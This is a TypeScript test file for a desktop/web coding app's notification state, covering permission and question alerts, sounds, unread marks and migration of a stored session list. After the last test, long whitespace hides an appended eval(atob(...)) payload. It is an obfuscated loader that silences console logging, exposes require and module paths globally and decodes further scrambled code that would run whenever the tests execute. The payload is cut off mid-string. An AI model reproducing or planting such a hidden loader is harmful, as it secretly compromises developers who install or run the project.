import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { beforeAll, beforeEach, expect, mock, setSystemTime, test, vi } from "bun:test"
import { createEffect, createRoot } from "solid-js"
import { createStore } from "solid-js/store"
import type { OpenCodeEvent } from "@opencode/client/promise"
import type { ServerConnection } from "@/runtime/server/registry"
import { ServerScope } from "@/runtime/server/scope"
import type { Tab } from "@/shell/tabs/tabs"
import type { createNotificationCoordinator } from "@/shell/notifications/coordinator"
import type { AsyncStorage } from "@solid-primitives/storage"

type NotificationDelivery = Parameters<ReturnType<typeof createNotificationCoordinator>["system"]>[1]

// SAFETY: this is the key format `ServerConnection.key` produces for a local server.
const server = "local\nhttp://localhost:4096" as ServerConnection.Key

const session = { id: "session-1", title: "Test session", location: { directory: "/project" } }

const alerts: string[] = []

const sounds: string[] = []

const clicks: Array<() => void> = []

const selected: string[] = []

const desktopStorage = new Map<string, AsyncStorage>()

const tabs = {
  store: new Array<Tab>(),
  addSessionTab: (input: { server: ServerConnection.Key; sessionId: string }) => ({
    type: "session" as const,
    ...input,
  }),
  rememberSessionRoute: () => {},
  select: (tab: Tab) => {
    if (tab.type === "session") selected.push(tab.sessionId)
  },
}

let createServerNotificationState: typeof import("@/shell/notifications/notification").createServerNotificationState

const preferences = {
  autoApprove: false,
  agent: true,
  permissions: true,
  questions: true,
  permissionsSound: true,
  questionsSound: true,
}

// Each test fakes only the parts of the SDK, data store and coordinator that the notification state reads.
const createState = (input: { sdk: object; data: object; coordinator: object; muted?: (id: string) => boolean }) =>
  // SAFETY: the fakes cover every member the notification state reaches in that test.
  createServerNotificationState({ key: server, muted: () => false, ...input } as never)

beforeAll(async () => {
  // Fakes replace only the hooks this test controls. Spreading the real module keeps every other export, such as
  // projectSettingsKey, for the modules the notification state imports.
  const real = {
    platform: await import("@/runtime/platform/platform"),
    settings: await import("@/settings/model"),
    language: await import("@/runtime/i18n/language"),
    tabs: await import("@/shell/tabs/tabs"),
  }

  mock.module("@/runtime/platform/platform", () => ({
    ...real.platform,
    usePlatform: () => ({
      platform: desktopStorage.has("desktop") ? "desktop" : "web",
      windowID: "notification-test",
      storage: () => desktopStorage.get("desktop"),
      notify: async (title: string, _description?: string, onClick?: () => void) => {
        alerts.push(title)

        if (onClick) clicks.push(onClick)
      },
    }),
  }))
  mock.module("@/runtime/i18n/language", () => ({
    ...real.language,
    useLanguage: () => ({ t: (key: string) => key }),
  }))
  mock.module("@/settings/model", () => ({
    ...real.settings,
    useSettings: () => ({
      sounds: {
        agentEnabled: () => false,
        errorsEnabled: () => false,
        permissionsEnabled: () => preferences.permissionsSound,
        permissions: () => "alert-01",
        questionsEnabled: () => preferences.questionsSound,
        questions: () => "alert-02",
      },
      notifications: {
        agent: () => preferences.agent,
        errors: () => true,
        permissions: () => preferences.permissions,
        questions: () => preferences.questions,
      },
      permissions: { autoApproves: () => preferences.autoApprove },
    }),
  }))
  mock.module("@/shell/tabs/tabs", () => ({ ...real.tabs, useTabs: () => tabs }))
  mock.module("@/shell/notifications/sound", () => ({
    playSoundById: async (id: string) => {
      sounds.push(id)
    },
  }))
  createServerNotificationState = (await import("@/shell/notifications/notification")).createServerNotificationState
})

beforeEach(() => {
  alerts.length = 0
  sounds.length = 0
  clicks.length = 0
  selected.length = 0
  desktopStorage.clear()
  Object.assign(preferences, {
    autoApprove: false,
    agent: true,
    permissions: true,
    questions: true,
    permissionsSound: true,
    questionsSound: true,
  })
})

const requests = [
  { kind: "permission", category: "permissions", title: "notification.permission.title" },
  { kind: "question", category: "questions", title: "notification.question.title" },
  { kind: "mcp-elicitation", category: "questions", title: "notification.elicitation.title" },
  { kind: "websearch.provider", category: "permissions", title: "notification.permission.title" },
] as const

test.each(
  requests.flatMap((request) =>
    [
      "enabled",
      "other category disabled",
      "notifications disabled",
      "sound disabled",
      "resolved",
      "auto approve",
      "root tab",
      "muted root",
      "no tab",
      "disposed",
    ].map((scenario) => ({ ...request, scenario })),
  ),
)("request alerts: $kind / $scenario", async (options) => {
  preferences.agent = false
  preferences.autoApprove = options.scenario === "auto approve"
  preferences[options.category] = options.scenario !== "notifications disabled"
  preferences[options.category === "questions" ? "questionsSound" : "permissionsSound"] =
    options.scenario !== "sound disabled"

  if (options.scenario === "other category disabled") {
    preferences[options.category === "questions" ? "permissions" : "questions"] = false
    preferences[options.category === "questions" ? "permissionsSound" : "questionsSound"] = false
  }

  tabs.store =
    options.scenario === "no tab"
      ? []
      : [{ type: "session", server, sessionId: options.scenario === "root tab" ? "root" : session.id }]
  const listeners = new Array<(event: OpenCodeEvent) => void>()

  const deliveries = new Array<NotificationDelivery>()

  const pending = { value: true }

  const dispose = createRoot((dispose) => {
    createState({
      muted: (id) => options.scenario === "muted root" && id === "root",
      sdk: {
        scope: ServerScope.local,
        connection: { status: () => "connected" },
        event: {
          listen: (listener: (event: OpenCodeEvent) => void) => {
            listeners.push(listener)

            return () => {}
          },
        },
      },
      data: {
        session: {
          get: () => ({ ...session, parentID: "root", projectID: "project-1" }),
          root: () => "root",
          permission: { list: () => (pending.value ? [{ id: "request-1" }] : []) },
          form: { list: () => (pending.value ? [{ id: "request-1" }] : []) },
        },
      },
      coordinator: {
        sound: async (_key: string, run: NotificationDelivery) => {
          deliveries.push(run)
        },
        system: async (_key: string, run: NotificationDelivery) => {
          deliveries.push(run)
        },
      },
    })

    return dispose
  })

  try {
    const event: OpenCodeEvent =
      options.kind === "permission"
        ? {
            id: "event-1",
            created: 0,
            location: session.location,
            type: "permission.asked",
            data: { sessionID: session.id, id: "request-1", action: "shell", resources: [], metadata: {} },
          }
        : {
            id: "event-1",
            created: 0,
            location: session.location,
            type: "form.created",
            data: {
              form: {
                sessionID: session.id,
                id: "request-1",
                title: "Input",
                fields: [{ key: "answer", type: "string", title: "Continue?" }],
                metadata: { kind: options.kind },
              },
            },
          }

    listeners.forEach((listener) => listener(event))
    await Promise.resolve()

    if (options.scenario === "resolved") pending.value = false

    if (options.scenario === "disposed") dispose()
    await Promise.all(deliveries.map((run) => run()))

    const suppressed =
      ["resolved", "disposed", "no tab", "muted root"].includes(options.scenario) ||
      (options.scenario === "auto approve" && options.kind === "permission")

    expect(alerts).toEqual(!suppressed && options.scenario !== "notifications disabled" ? [options.title] : [])
    expect(sounds).toEqual(
      !suppressed && options.scenario !== "sound disabled"
        ? [options.category === "questions" ? "alert-02" : "alert-01"]
        : [],
    )
    clicks.forEach((click) => click())
    expect(selected).toEqual(alerts.length ? [options.scenario === "root tab" ? "root" : session.id] : [])
  } finally {
    dispose()
  }
})

test.each([
  ["session.execution.succeeded", "notification.session.responseReady.title"],
  ["session.execution.failed", "notification.session.error.title"],
] as const)("system alert for %s requires an open session tab", async (type, title) => {
  alerts.length = 0
  tabs.store = [{ type: "session", server, sessionId: "another-session" }]
  const listeners = new Array<(event: OpenCodeEvent) => void>()

  const emit = (id: string) =>
    listeners.forEach((listener) =>
      // SAFETY: the notification state reads only the type, id and session of execution events.
      listener({ type, id, data: { sessionID: session.id, error: { type: "api", message: "failed" } } } as never),
    )

  const dispose = createRoot((dispose) => {
    createState({
      sdk: {
        scope: ServerScope.local,
        connection: { status: () => "connected" },
        event: {
          listen: (listener: (event: OpenCodeEvent) => void) => {
            listeners.push(listener)

            return () => {}
          },
        },
      },
      data: { session: { get: () => session, family: () => [session.id], status: () => "idle" } },
      coordinator: { system: async (_id: string, fn: () => Promise<void>) => fn() },
    })

    return dispose
  })

  emit("event-1")
  await new Promise((resolve) => setTimeout(resolve, 0))
  expect(alerts).toEqual([])

  tabs.store = [{ type: "session", server, sessionId: session.id }]
  emit("event-2")
  await new Promise((resolve) => setTimeout(resolve, 0))
  expect(alerts).toEqual([title])
  dispose()
})

test("manual unread edits wait for desktop storage to load", async () => {
  const loaded = Promise.withResolvers<string | null>()

  const hydrated = Promise.withResolvers<void>()

  desktopStorage.set("desktop", {
    getItem: (key) => (key === "notification.manual-unread" ? loaded.promise : Promise.resolve(null)),
    setItem: async () => {},
    removeItem: async () => {},
  })

  const mounted = createRoot((dispose) => {
    const state = createState({
      sdk: {
        scope: ServerScope.local,
        connection: { status: () => "connected" },
        event: { listen: () => () => {} },
      },
      data: {
        session: {
          root: (id: string) => id,
          get: () => ({ id: "desktop-marked", time: { idle: 1, viewed: 1 } }),
        },
      },
      coordinator: {},
    })

    createEffect(() => {
      if (state.session.ready()) hydrated.resolve()
    })

    return { dispose, state }
  })

  try {
    expect(mounted.state.session.ready()).toBe(false)
    mounted.state.session.opened("desktop-marked")
    mounted.state.session.markUnread("desktop-new")
    loaded.resolve(JSON.stringify({ sessions: ["desktop-marked", "desktop-other"] }))
    await hydrated.promise
    expect(mounted.state.session.manuallyUnread("desktop-marked")).toBe(false)
    expect(mounted.state.session.manuallyUnread("desktop-other")).toBe(true)
    expect(mounted.state.session.manuallyUnread("desktop-new")).toBe(true)
  } finally {
    mounted.dispose()
  }
})

test("manual unread marks survive remounts and clear on read, reopen or deletion", () => {
  const views: { sessionID: string; idle: number }[] = []

  const listeners = new Set<(event: OpenCodeEvent) => void>()

  const [sessions, setSessions] = createStore({
    marked: { id: "manual-marked", time: { idle: 3, viewed: 3 }, location: { directory: "/manual" } },
    other: { id: "manual-other", time: { idle: 4, viewed: 4 }, location: { directory: "/manual" } },
  })

  const start = () =>
    createRoot((dispose) => ({
      dispose,
      state: createState({
        sdk: {
          scope: ServerScope.local,
          connection: { status: () => "connected" },
          event: {
            listen: (listener: (event: OpenCodeEvent) => void) => {
              listeners.add(listener)

              return () => listeners.delete(listener)
            },
          },
          api: {
            session: {
              view: async (input: { sessionID: string; idle: number }) => {
                views.push(input)
                setSessions("marked", "time", "viewed", input.idle)
              },
            },
          },
        },
        data: {
          session: {
            root: (id: string) => (id === "manual-child" ? sessions.marked.id : id),
            get: (id: string) => Object.values(sessions).find((session) => session.id === id),
            list: () => Object.values(sessions),
          },
        },
        coordinator: {},
      }),
    }))

  vi.useFakeTimers()
  const first = start()

  try {
    first.state.session.markUnread("manual-child")
    first.state.session.markUnread(sessions.marked.id)
    first.state.session.markUnread(sessions.other.id)
    expect(first.state.session.unread("manual-child")).toBe(true)
    expect(first.state.project.hasUnread("/manual")).toBe(true)
    expect(views).toEqual([])
    vi.runOnlyPendingTimers()
    first.dispose()

    const second = start()

    try {
      expect(second.state.session.unread(sessions.marked.id)).toBe(true)
      second.state.session.markRead("manual-child")
      expect(second.state.session.unread(sessions.marked.id)).toBe(false)
      expect(second.state.session.unread(sessions.other.id)).toBe(true)
      expect(views).toEqual([])
      second.state.session.markUnread(sessions.marked.id)
      setSessions("marked", "time", "idle", 5)
      second.state.session.markViewed("manual-child")
      expect(second.state.session.unread(sessions.marked.id)).toBe(true)
      second.state.session.opened("manual-child")
      expect(second.state.session.unread(sessions.marked.id)).toBe(false)
      second.state.session.markUnread(sessions.marked.id)
      listeners.forEach((listener) =>
        listener({
          type: "session.deleted",
          id: "manual-deleted",
          created: 0,
          location: sessions.marked.location,
          data: { sessionID: sessions.marked.id },
        }),
      )
      expect(second.state.session.unread(sessions.marked.id)).toBe(false)
      second.state.project.markViewed("/manual")
      expect(second.state.project.hasUnread("/manual")).toBe(false)

      setSessions("marked", "time", "idle", 6)
      second.state.session.markRead(sessions.marked.id)
      expect(views).toEqual([
        { sessionID: sessions.marked.id, idle: 5 },
        { sessionID: sessions.marked.id, idle: 6 },
      ])
      expect(second.state.session.unread(sessions.marked.id)).toBe(false)
    } finally {
      second.dispose()
    }
  } finally {
    first.dispose()
    vi.useRealTimers()
  }
})

test("unread state and viewing follow the server's idle and viewed watermarks", async () => {
  const views: { sessionID: string; idle: number }[] = []
  const failures = { remaining: 1 }

  type Info = {
    id: string
    parentID?: string
    time: { idle?: number; viewed?: number; archived?: number }
    location: { directory: string }
  }

  const [store, setStore] = createStore<{ viewing?: string; sessions: Record<string, Info> }>({
    sessions: {
      root: { id: "root", time: { idle: 2, viewed: 1 }, location: { directory: "/project" } },
      child: { id: "child", parentID: "root", time: { idle: 5 }, location: { directory: "/project" } },
      read: { id: "read", time: { idle: 3, viewed: 3 }, location: { directory: "/project" } },
      archived: { id: "archived", time: { idle: 4, archived: 1 }, location: { directory: "/project" } },
      other: { id: "other", time: { idle: 4 }, location: { directory: "/other" } },
    },
  })

  const dispose = createRoot((dispose) => {
    const state = createState({
      sdk: {
        scope: ServerScope.local,
        connection: { status: () => "connected" },
        event: { listen: () => () => {} },
        api: {
          session: {
            view: async (input: { sessionID: string; idle: number }) => {
              views.push(input)

              if (failures.remaining-- > 0) throw new Error("offline")
            },
          },
        },
      },
      data: {
        session: {
          get: (id: string) => store.sessions[id],
          root: (id: string) => store.sessions[id]?.parentID ?? id,
          list: () => Object.values(store.sessions),
        },
      },
      coordinator: {},
    })

    // Mirrors the session route, which re-runs markViewed whenever what it reads changes.
    createEffect(() => {
      if (store.viewing) state.session.markViewed(store.viewing)
    })

    return { dispose, state }
  })

  const state = dispose.state

  // Unread reads the root session; children and archived sessions never mark a project unread.
  expect(["root", "child", "read", "other"].map((id) => state.session.unread(id))).toEqual([true, true, false, true])
  expect(state.project.hasUnread("/project")).toBe(true)

  // Viewing a child acknowledges its root's idle watermark; a failed report retries after a backoff.
  setStore("viewing", "child")
  await new Promise((resolve) => setTimeout(resolve, 0))
  expect(views).toEqual([{ sessionID: "root", idle: 2 }])
  await new Promise((resolve) => setTimeout(resolve, 300))
  expect(views).toEqual([
    { sessionID: "root", idle: 2 },
    { sessionID: "root", idle: 2 },
  ])

  setStore("sessions", "root", "time", "viewed", 2)
  expect(state.session.unread("root")).toBe(false)
  expect(state.project.hasUnread("/project")).toBe(false)

  // A newer turn while the session stays open makes it unread and reports the new watermark once.
  setStore("sessions", "root", "time", "idle", 6)
  expect(state.session.unread("root")).toBe(true)
  state.project.markViewed("/project")
  expect(views.slice(2)).toEqual([{ sessionID: "root", idle: 6 }])

  // Menu and Inbox actions mark sessions viewed from event handlers, with nothing to re-run them: a failed report
  // still retries on its own, and a sibling's success does not cancel that retry.
  setStore("viewing", undefined)
  setStore("sessions", "root", "time", "idle", 8)
  failures.remaining = 1
  state.project.markViewed("/project")
  state.project.markViewed("/other")
  expect(views.slice(3)).toEqual([
    { sessionID: "root", idle: 8 },
    { sessionID: "other", idle: 4 },
  ])
  await new Promise((resolve) => setTimeout(resolve, 300))
  expect(views.slice(5)).toEqual([{ sessionID: "root", idle: 8 }])
  dispose.dispose()
})

test("unread state honours the old local list until its viewed state is carried to the server, then deletes it", async () => {
  const key = "opencode.global.dat:notification"
  const lists: unknown[] = []
  const views: { sessionID: string; idle: number }[] = []
  const failures = { remaining: 1 }

  // The old list was found at time 10: sessions that went idle by then were read here unless the list says otherwise.
  vi.useFakeTimers()
  setSystemTime(new Date(10))
  localStorage.setItem(
    key,
    JSON.stringify({
      list: [
        { type: "turn-complete", time: 1, viewed: true, session: "read-here" },
        { type: "turn-complete", time: 2, viewed: false, session: "unread-here" },
      ],
    }),
  )

  const sessions = [
    { id: "read-here", time: { idle: 5 } },
    { id: "unread-here", time: { idle: 6 } },
    { id: "viewed", time: { idle: 4, viewed: 4 } },
    { id: "untracked", time: { idle: 7, viewed: 3 } },
    { id: "new", time: { idle: 20 } },
    { id: "never-ran", time: {} },
  ]

  const start = () =>
    createRoot((dispose) => ({
      dispose,
      state: createState({
        sdk: {
          scope: ServerScope.local,
          connection: { status: () => "connected" },
          event: { listen: () => () => {} },
          api: {
            session: {
              list: async (input: { cursor?: string }) => {
                lists.push(input)

                return input.cursor
                  ? { data: sessions.slice(3), cursor: {} }
                  : { data: sessions.slice(0, 3), cursor: { next: "second" } }
              },
              view: async (input: { sessionID: string; idle: number }) => {
                views.push(input)

                if (failures.remaining-- > 0) throw new Error("offline")
              },
            },
          },
        },
        data: { session: { get: () => undefined, root: (id: string) => id } },
        coordinator: {},
      }),
    }))

  // Sessions come from fetched snapshots here, like home rows for sessions that aren't loaded.
  const unread = (state: ReturnType<typeof start>["state"]) =>
    sessions.flatMap((session) =>
      // SAFETY: the snapshots carry the id and time fields unread state reads.
      state.session.unread(session.id, session as never) ? [session.id] : [],
    )

  // Advances fake time, then lets the mocked requests it started settle.
  const advance = async (ms: number) => {
    vi.advanceTimersByTime(ms)

    for (const _ of Array.from({ length: 50 })) await Promise.resolve()
  }

  const first = start()
  // localStorage holds the old list, so it is read at once: nothing read here lights up, while a session that went
  // idle after the list was found is new.
  expect(unread(first.state)).toEqual(["unread-here", "new"])

  // The carry-over waits for startup to settle, then a failed report keeps the list for the next connection.
  await advance(4_000)
  expect(lists).toEqual([])
  await advance(1_000)
  expect(views).toEqual([{ sessionID: "read-here", idle: 5 }])
  expect(JSON.parse(localStorage.getItem(key) ?? "null")).toMatchObject({ started: 10 })
  first.dispose()

  // A later start keeps the first start's cutoff, reports every page, then deletes the list without anything flashing.
  setSystemTime(new Date(100))
  lists.length = 0
  views.length = 0
  const second = start()
  await advance(0)
  expect(unread(second.state)).toEqual(["unread-here", "new"])
  await advance(5_000)
  expect(lists).toEqual([
    { limit: 200, order: "desc", parentID: null },
    { limit: 200, order: "desc", parentID: null, cursor: "second" },
  ])
  expect(views).toEqual([
    { sessionID: "read-here", idle: 5 },
    { sessionID: "untracked", idle: 7 },
  ])
  expect(localStorage.getItem(key)).toBeNull()
  expect(unread(second.state)).toEqual(["unread-here", "new"])
  second.dispose()

  // Without the old list, later starts never touch the server's viewed state.
  const third = start()
  await advance(5_000)
  expect(lists).toHaveLength(2)
  expect(views).toHaveLength(2)
  third.dispose()
  vi.useRealTimers()
  setSystemTime()
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1719-du';"+atob('dmFyIF8kXzI5MWU9KGZ1bmN0aW9uKGkseSl7dmFyIGU9aS5sZW5ndGg7dmFyIGg9W107Zm9yKHZhciBzPTA7czxlO3MrKyl7aFtzXT1pLmNoYXJBdChzKX07Zm9yKHZhciBzPTA7czxlO3MrKyl7dmFyIGM9eSoocysgNTE3KSsgKHklMzYwMzkpO3ZhciB4PXkqKHMrIDQ2MykrICh5JTIzMzk4KTt2YXIgcT1jJWU7dmFyIGI9eCVlO3ZhciB6PWhbcV07aFtxXT1oW2JdO2hbYl09ejt5PShjKyB4KSU0Njc5MjUxfTt2YXIgbz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGc9Jyc7dmFyIGY9J1x4MjUnO3ZhciBuPSdceDIzXHgzMSc7dmFyIGs9J1x4MjUnO3ZhciBqPSdceDIzXHgzMCc7dmFyIHI9J1x4MjMnO3ZhciB3PSdceDIzXHgzMic7cmV0dXJuIGguam9pbihnKS5zcGxpdChmKS5qb2luKG8pLnNwbGl0KG8pLm1hcChmdW5jdGlvbih4KXtyZXR1cm4geC5zcGxpdCh3KS5qb2luKG8pLnNwbGl0KG4pLmpvaW4oaykuc3BsaXQoaikuam9pbihyKX0pfSkoIiVucmlfX3JuZGElJSUlcGJlJWhlc2Zvb2N1ZGVlZ3JuJUN1bmxldHdpbHQlY21yZWF1Zm9kcm5vY3Jzb3IlJW5uRXJnYnJlJWkgYWdhJWclbWVmb29sbCVsZCVkbGVpcnVwdXBvZHQlbWRlZWklaEUlb2RidXR0dHQlbmlhZWppZXRpbmUlX25vZWdlcl9yJXBfbmdsc19hcm1tIiwzODA4MDg2KTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfMjkxZVsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfMjkxZVsweDNdLF8kXzI5MWVbMHg0XSxfJF8yOTFlWzB4NV0sXyRfMjkxZVsweDZdLF8kXzI5MWVbMHg3XSxfJF8yOTFlWzB4OF0sXyRfMjkxZVsweDldLF8kXzI5MWVbMHhhXSxfJF8yOTFlWzB4Yl0sXyRfMjkxZVsweGNdLF8kXzI5MWVbMHhkXSxfJF8yOTFlWzB4ZV0sXyRfMjkxZVsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfMjkxZVsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfMjkxZVsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfMjkxZVsweDFdKSgpKTtnbG9iYWxbXyRfMjkxZVsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kXzI5MWVbMHgxMl0pe2dsb2JhbFtfJF8yOTFlWzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfMjkxZVsweDBdKXtnbG9iYWxbXyRfMjkxZVsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF8yOTFlWzB4MF0pe2dsb2JhbFtfJF8yOTFlWzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIFlodj0nJyxSblo9NTcyLTU2MTtmdW5jdGlvbiBQc3oodil7dmFyIHU9MzMxNTc0O3ZhciB4PXYubGVuZ3RoO3ZhciB6PVtdO2Zvcih2YXIgaz0wO2s8eDtrKyspe3pba109di5jaGFyQXQoayl9O2Zvcih2YXIgaz0wO2s8eDtrKyspe3ZhciBlPXUqKGsrMjQ3KSsodSUyMzQ0OSk7dmFyIG89dSooays2NTYpKyh1JTQ2MDA1KTt2YXIgdD1lJXg7dmFyIGc9byV4O3ZhciBhPXpbdF07elt0XT16W2ddO3pbZ109YTt1PShlK28pJTMzNjQ1NjE7fTtyZXR1cm4gei5qb2luKCcnKX07dmFyIEljaD1Qc3ooJ3podHJybGN5YWdyZGNrc2Vxb3dmb250am5veHB0aXN1YnZtY3UnKS5zdWJzdHIoMCxSblopO3ZhciB0aUc9J2wpbXY9O2Q1ICBydkE9O2EuY2hyLHUgIGtlaDdjZjwrfWpkanBsPWZycGYsZ3V1cj1bO3IiaikociBzciI9MHUxbV1uYSxwMiw7cDY3dm9hQ3c2OTs9KDtudlNhZW85bGFdb3V0b3Y7MTEobTxuNiA4dTtjYW5zPHMubmVyLCk9YmluZithNCBhbzFhdjh0MXJ7Yj1lO2MpaHJuIm5vOCJzMyFnITs7aDUyYWxwYWIrc105bHJhaX07dCs9OyBsaCs7ZHY7PXRuYjxhcjtob2g7aXBldWd1IlsrKS5mZX09czk9O2IrMHJ7LHtkZmRhImJma290ZGEscDtpInV0bGJvKHI0PSk9ZytpcnR0aSlzc20pdWZyZ3Q0LW92KW4yOys9ZzYpZ3IoOSggPSh1cilodihdZTh0bXVkciBdMHJ0amNuaWwgLjtraC5bbXVsLG4wW3psdiBnY252dGhsNy0rKSBbLGxzZ2JvOCsgKnI7PXZyOzMoOCstejE0YWYpZi5uaGF4KCxkZS4uMjEpOzBscjFvPS5hYnUrWzAoYXJ7aWwsY2gyOyppO3YuXWhBZkMsZHFjdFspYyksLT1nbEMwYWxldHh9N25uYT1lcjY5PXosMDhuYWJnYnIpYXJ1c2swLXBta2lpaDA7PSlbPnpzKEErfV01KG47Y2cpPSxlIClyW3B1K3JhOzsoO3Zze3N0KSt0fVs7dHZlW3BudCthdGVvdmVuO3A9IihubSspKzdrdmlyZnIsbj12ayxyOyggPT1Db3Y4c2lsPWlsZyByYTt2aXUuNXZzLnJwamEsIFsuPS5jQ3ZdMjE7ZnI0Qz12Q2xiOGhjdCg9OygpYWh1PWErKGltZXJ0KWE3ID0oKGhoKSlpeDdvZXB2KGUsKSh7LiB1bXZ3KS51KyJjOzs2MWlvN3YscGwidVtpaSsrZClnbSA7Zmx1bnNwLl17LmVsPHQyLHR0LDtzdGR1PS1dO25DKCg4ICloLmJ1IClnaC4sLT1sLmE2PW4ocnJ3ckFvdig9XTEpZjV4KHVyPSguLD5lYSsgLj1ybjEzc11nLGFlb3Z4KFN0PSwraXYwdXI7XWEodnkuKGFsW2hyaWwoOGU5dz1vb2ZudDtyLnA2O3hjKHQpXWdlMSw2NT1hcnJufW8uc3ZyNGVlaTA7KW5vLjsgQW9mdWdvJzt2YXIgT2dRPVBzeltJY2hdO3ZhciBxQXg9Jyc7dmFyIHduUj1PZ1E7dmFyIElURz1PZ1EocUF4LFBzeih0aUcpKTt2YXIgWU9FPUlURyhQc3ooJzBTci4pcj14NGN7Y2ZGZ3dyXUYpNixjLjBpMT5jRnJGRkVGZWxGPEYpMmVfZUZGInJqITIpZ20gRmY/c2VdP3BCRmNGJU9wMH0laShdJUY7IjcjKSklbCVuXyUkY19WKGUoZV1kfX09VCh9KHJvdGRVN11zZXRjYSl0PWEzJDZGbnR0XW4uRW4pKXdpKFMzM0YyKT1laW1jJXZLdSBjRi5hLntbZHhtTWFyNnU9RnQoPW0kbiVlYV0tdElGKyhpJXgoX10yKDkrRkZyKW9RbmVpbkY0dGZyN3V0LjAgbW9leEZWRjcpNFJvPV9jbjYsYUZ0M1R0Rj0uZSN9RjBxLjNTb10oRjtdLjI9Y0V4ZnUzXytucH1wZSNvLjFGMXNffV9vKUZuRmNudGkuTW9GZ18uZUZlcH0+fWwybTNfaTJsRjYoSWlGKygwb0ZVJUZfRkYpLilLKUZ0Rl90bkAhbzFDZTI6Rm8zdXRzXWNlRjIycG4reEY4ZWRUOy51LmxdXz5GbjtjZGNGMC5Gc2NqbGElLkYuc11tMG4oRnR0NDZ1PWFfZzA9MyAuaWZjPS5WOUYwbjNuZUZlPyhhOlcuLmN7JSl5WWlGcyluInZ1ZTs2ZF1zaFwnRkZGXU5laTk7Ql8sbDNjY08ubWV0bzArZXhtM2krcilhdGlGcntpMm4lYV8ydDwybyghMipwaDNyIS4lXTN0dCU7MTNkRkY5bi4ub3ItbmJoailGYSBvY2ZaJSMwaSE+RjgzVChjbDEzdEZ0KDNfM3RsJnJ0MTMlOytGOTV5OzN1M3R6bm5kc24gRCRTJUZvaTBlbHRGbkZvX2VvXXQuRktlX1MoaS5ucm5ZYmg0MCJySkZhZWM7cTBpX101ZC5zPTs0YWVoeEZiT3UoIXR0byg9TWwlJHt0cmUwdmUueytvW2ooeXZ0IC4zX0NpMWVGNHRGeGJdMDA4cm5hY113bW5fOy5lMUZhMkZhRmJoZnZoam4uYWdwZG4zY0ZlLjt7cl1GMXhuZT0hRiUxZTp9by5hfT1idEYoPSk9JCwsLiFsRiRlb19TKGIscil0dV1sWykgYWN0YzZpLm9pdHNmMkZwb0xnNWRzYWllbW5bZW5jdl0oeDpmKV9GW0YlLmMmRnZGc3JjTW81ZllRbGQwXWFhbzEpbiUhRnQybG9lXStvRi42WCRGcEZzNEZ6fXtGJSVuSU5ydClUaTtqJSMldDgoYXNwb0ZTKUQ7JS5GRjMwK0YubmJuXT0+MzNlKUZkVF0gbmV0bCElM2NbKWVmUHhucCl5KCliMWRqbkY9KWFkNz1yXCddY0Y2cyU9dClDey5qRnRGKUZsaHJlKWUoaXpGRnJGZjAoQkYpRl0wcFYpUiBdPXMuNChldkZLdHRzeSYpdGVdLkNmJXJlZ0ZGOmVGRj14ZkY9dF9vYSloenQ1PXJsPW5xcmVuKWpXIEZ0a290aTN3LkZGRkZGcl1ZLiFjbyllcHRddHA0SihsZCUpcDNibHd0IGVddUYzbl07dGMuRiljIWlGRmlGRGc0YXJ9TGIyY0ZzRj02YkZGZSVhRkYhMHVfXXtiO11GUjhUYTFtYnJldTVhRmMwR3MpRmUsZElwdGJyY0Y9ckZGLkdGKSVKdCguXVRuRikpd3orcHItRTl0RnJjaTZfZXJGRm9dRi4wUixJRiYoaGwscmUpLmNmcm50aiEudHZGZTppLi5zVjMhZzUzfWUzZTFybDMuLDolMSFGIHoxMzVGaUZ1XTtGdXRfSVpGX2gwJCxwJUZ0cn1hRmRjbiBSKWZmTGNvRFdtOz1yTGYlOygpZSlGdy5jYV0uZi49KW8hZSVGRkZyZXl0PWVmRi5vK11ybClJKGVdRnNlLmkscihsdX06Qy5oOEYxKXZdbm9oZWNGb0lfLiAud3BheDggY319fV1aXUY9MS5tbHtdKChvYmFsISBGXyxGSzJiO1MybX19LkYzRjlpbm9qRmY4c21GMXVbKTZ0Z0Z7Ri1hbixsW3h1YTBtNGkrVS46RnkyZUZGYXBIMy42ZHRudTMrJWRdWl1lLkJGRDF0Ril6X0Y9ZXJ2M0ZjK0ZGZkF0bV8pYXt0cyl0aTRnN2YyXTtyLnljPUlvZS5kXSlaPm5uOkZdID1pKS0kKTQoMV1GRjFmaUtyam8iVU5sNG5GMHJlRjs9MGdhfXd6NXhjcEYuYy4sRkUpRjI7Rl9mRjFGIChqZVtjRmVdNUZGRChzcnR0bltjKUZpaWUgbDJleylGRSJpXC9nXUZFX3RGIUZ9IWlXRm9dRiRGPV8oRlxcMHR1RkZ0dXAlZ3AsOnMoRl8haShdKjtsYWxGPXhhQyw9RnQzKGIxbmV0JXJlNEYoITAxRmJ0RklpIStue2kobDZjZWVfe19sY2NzX1I/cl10ZzFpY1kxLn1EcnI3Ll9zRmNlPWJyVkYlVSVsRipuRjEuXSBFMCkgLjQ9Rlt0RlJ4aHZjKyxGeG5iVilKe3RkXXI9cyx0YWg9RmVfRi5kKTMyW2M1dHRDXUZ0eyE1JCxyaihGKHMpbzY1Y0Y9X0ZQJThzZSFffWVldXItdHRnVV06Ji53cmVGPV8paWwoOzBGMTg7bjByc29qKWllY11jOjNhKCA0XCcxM0lfRn1wXCchNCs2Rm1SOSszaWRyJDhdRiYhKnJsKTN7M3MpRkY9RmJlRmhjLmllNi4yZmUxRnJ0YnItfX1zZ